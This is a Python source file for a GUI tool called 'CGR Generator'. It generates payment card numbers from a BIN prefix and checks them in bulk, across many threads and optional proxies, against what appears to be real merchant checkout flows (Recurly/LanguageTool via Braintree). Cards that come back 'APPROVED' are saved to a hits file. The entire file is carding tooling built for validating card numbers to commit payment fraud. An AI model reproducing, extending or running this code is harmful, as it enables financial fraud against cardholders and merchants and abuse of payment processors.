"""Tool 4: CGR Generator — BIN-based CC generation with Luhn + auth check via braintree (Recurly/LanguageTool)."""
import os, sys, re
from concurrent.futures import ThreadPoolExecutor, as_completed
import customtkinter as ctk

_BASE = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
if _BASE not in sys.path: sys.path.insert(0, _BASE)

from app.utils import (RED, RED_HOVER, BG_DARK, BG_CARD, BORDER, FG_WHITE, FG_DIM, FG_GREEN, FG_RED,
                        FONT, FONT_SMALL, FONT_MONO, FONT_TITLE,
                        make_red_button, make_button, make_entry, make_label, make_results_box,
                        ThreadedTask, generate_cards, ProxyToggle)


class GeneratorTool(ctk.CTkFrame):
    def __init__(self, master, log_panel):
        super().__init__(master, fg_color='#0d0d0d')
        self.log = log_panel
        self._task = None

        make_label(self, text="CGR Generator", font=FONT_TITLE).pack(anchor='w', pady=(0, 10))

        # BIN row
        bin_row = ctk.CTkFrame(self, fg_color='transparent')
        bin_row.pack(fill='x', pady=(0, 6))
        make_label(bin_row, text="BIN:").pack(side='left', padx=(0, 5))
        self.bin_entry = make_entry(bin_row, placeholder="404809 or 4048098394", width=200)
        self.bin_entry.pack(side='left', padx=(0, 15))

        make_label(bin_row, text="MM:").pack(side='left', padx=(0, 3))
        self.mm_entry = make_entry(bin_row, placeholder="xx", width=50)
        self.mm_entry.pack(side='left', padx=(0, 10))

        make_label(bin_row, text="YY:").pack(side='left', padx=(0, 3))
        self.yy_entry = make_entry(bin_row, placeholder="xx", width=50)
        self.yy_entry.pack(side='left', padx=(0, 10))

        make_label(bin_row, text="CVV:").pack(side='left', padx=(0, 3))
        self.cvv_entry = make_entry(bin_row, placeholder="xxx", width=60)
        self.cvv_entry.pack(side='left', padx=(0, 15))

        make_label(bin_row, text="Qty:").pack(side='left', padx=(0, 3))
        self.qty_entry = make_entry(bin_row, placeholder="10", width=70)
        self.qty_entry.insert(0, "10")
        self.qty_entry.pack(side='left')

        # settings
        settings = ctk.CTkFrame(self, fg_color='transparent')
        settings.pack(fill='x', pady=(0, 6))
        make_label(settings, text="Threads:").pack(side='left', padx=(0, 5))
        self.thread_slider = ctk.CTkSlider(settings, from_=1, to=50, number_of_steps=49, width=130)
        self.thread_slider.set(10)
        self.thread_slider.pack(side='left', padx=(0, 5))
        self.thread_lbl = ctk.CTkLabel(settings, text="10", font=FONT_SMALL, text_color=FG_DIM, width=30)
        self.thread_lbl.pack(side='left', padx=(0, 12))
        self.thread_slider.configure(command=lambda v: self.thread_lbl.configure(text=str(int(v))))

        self.proxy_toggle = ProxyToggle(settings)
        self.proxy_toggle.pack(side='left', padx=(10, 0))

        # buttons
        btn_row = ctk.CTkFrame(self, fg_color='transparent')
        btn_row.pack(fill='x', pady=(0, 6))
        self.gen_btn = make_red_button(btn_row, "Generate", command=self._generate)
        self.gen_btn.pack(side='left', padx=(0, 8))
        self.genchk_btn = make_red_button(btn_row, "Gen + CHK", command=self._gen_chk)
        self.genchk_btn.pack(side='left', padx=(0, 8))
        self.stop_btn = ctk.CTkButton(btn_row, text="Stop", font=FONT, fg_color='#333',
                                       hover_color='#444', command=self._stop, state='disabled')
        self.stop_btn.pack(side='left')

        # info label
        make_label(self, text="Gen+CHK uses braintree.py (Recurly/LanguageTool) — no API needed.",
                   font=FONT_SMALL, text_color=FG_DIM).pack(anchor='w', pady=(0, 4))

        # progress
        self.progress = ctk.CTkProgressBar(self, progress_color=RED, fg_color='#222')
        self.progress.set(0)
        self.progress.pack(fill='x', pady=(2, 2))
        self.counter_lbl = make_label(self, text="Ready", font=FONT_SMALL)
        self.counter_lbl.pack(anchor='w')

        # output
        self.output = ctk.CTkTextbox(self, font=FONT_MONO, fg_color='#0e0e0e', text_color=FG_WHITE)
        self.output.pack(fill='both', expand=True, pady=(4, 0))

    def _write(self, text):
        def _w():
            self.output.insert('end', text + '\n')
            self.output.see('end')
        try: self.after(0, _w)
        except: pass

    def _update_counter(self, text):
        try: self.after(0, lambda: self.counter_lbl.configure(text=text))
        except: pass

    def _update_progress(self, val):
        try: self.after(0, lambda: self.progress.set(min(val, 1.0)))
        except: pass

    def _done(self):
        try:
            self.after(0, lambda: self.gen_btn.configure(state='normal'))
            self.after(0, lambda: self.genchk_btn.configure(state='normal'))
            self.after(0, lambda: self.stop_btn.configure(state='disabled'))
        except Exception: pass

    def _generate(self):
        """Just generate cards and display — no checking."""
        bin_val = self.bin_entry.get().strip()
        if not bin_val or len(bin_val) < 6:
            self.log.log("Enter at least 6-digit BIN.")
            return
        mm = self.mm_entry.get().strip()
        yy = self.yy_entry.get().strip()
        cvv = self.cvv_entry.get().strip()
        qty = int(self.qty_entry.get().strip() or '10')
        qty = max(1, min(qty, 10000))

        cards = generate_cards(bin_val, mm, yy, cvv, qty)
        self.output.delete('1.0', 'end')
        for c in cards:
            self._write(c)
        self.log.log(f"Generated {len(cards)} cards (BIN: {bin_val})")
        self._update_counter(f"Generated {len(cards)} cards.")

    def _gen_chk(self):
        """Generate cards then check each via braintree.py (process_card)."""
        if self._task and self._task.running: return
        bin_val = self.bin_entry.get().strip()
        if not bin_val or len(bin_val) < 6:
            self.log.log("Enter at least 6-digit BIN.")
            return

        mm = self.mm_entry.get().strip()
        yy = self.yy_entry.get().strip()
        cvv = self.cvv_entry.get().strip()
        qty = int(self.qty_entry.get().strip() or '10')
        qty = max(1, min(qty, 10000))
        threads = int(self.thread_slider.get())
        use_proxy = self.proxy_toggle.is_on()

        cards = generate_cards(bin_val, mm, yy, cvv, qty)
        self.output.delete('1.0', 'end')
        self.progress.set(0)

        self.gen_btn.configure(state='disabled')
        self.genchk_btn.configure(state='disabled')
        self.stop_btn.configure(state='normal')
        self.log.log(f"Gen+CHK: {len(cards)} cards via braintree...")

        self._task = ThreadedTask(self._run_chk, on_done=self._done,
                                  cards=cards, threads=threads, use_proxy=use_proxy)
        self._task.start()

    def _stop(self):
        if self._task: self._task.stop()
        self._done()
        self._update_counter("Stopped")

    def _run_chk(self, cards, threads, use_proxy, stop_flag=None):
        from app.settings import get_proxy_formatted

        try:
            from braintree import process_card
        except ImportError:
            sys.path.insert(0, _BASE)
            from braintree import process_card

        proxy_str = None
        if use_proxy:
            proxy_str = get_proxy_formatted()

        total = len(cards)
        done = 0
        live = 0
        hits_path = os.path.join(_BASE, 'cgrhits.txt')

        def _chk(c):
            return process_card(c, proxy=proxy_str)

        with ThreadPoolExecutor(max_workers=threads) as pool:
            futs = {pool.submit(_chk, c): c for c in cards}
            for fut in as_completed(futs):
                if stop_flag and stop_flag.is_set(): break
                card_line = futs[fut]
                done += 1
                try:
                    res = fut.result().strip()
                    self._write(f"  [{done}/{total}] {res}")
                    if 'APPROVED' in res:
                        live += 1
                        with open(hits_path, 'a') as f:
                            f.write(card_line + '\n')
                        self.log.log(f"HIT: {card_line[:20]}...")
                except Exception as e:
                    self._write(f"  [{done}/{total}] ERROR: {e}")
                self._update_progress(done / total)
                self._update_counter(f"[{done}/{total}] LIVE: {live}")

        self._write(f"\nDone. {live} APPROVED / {total} total.")
        self.log.log(f"Gen+CHK done. {live} hits / {total}")
        self._update_counter(f"Done. {live} APPROVED / {total}")
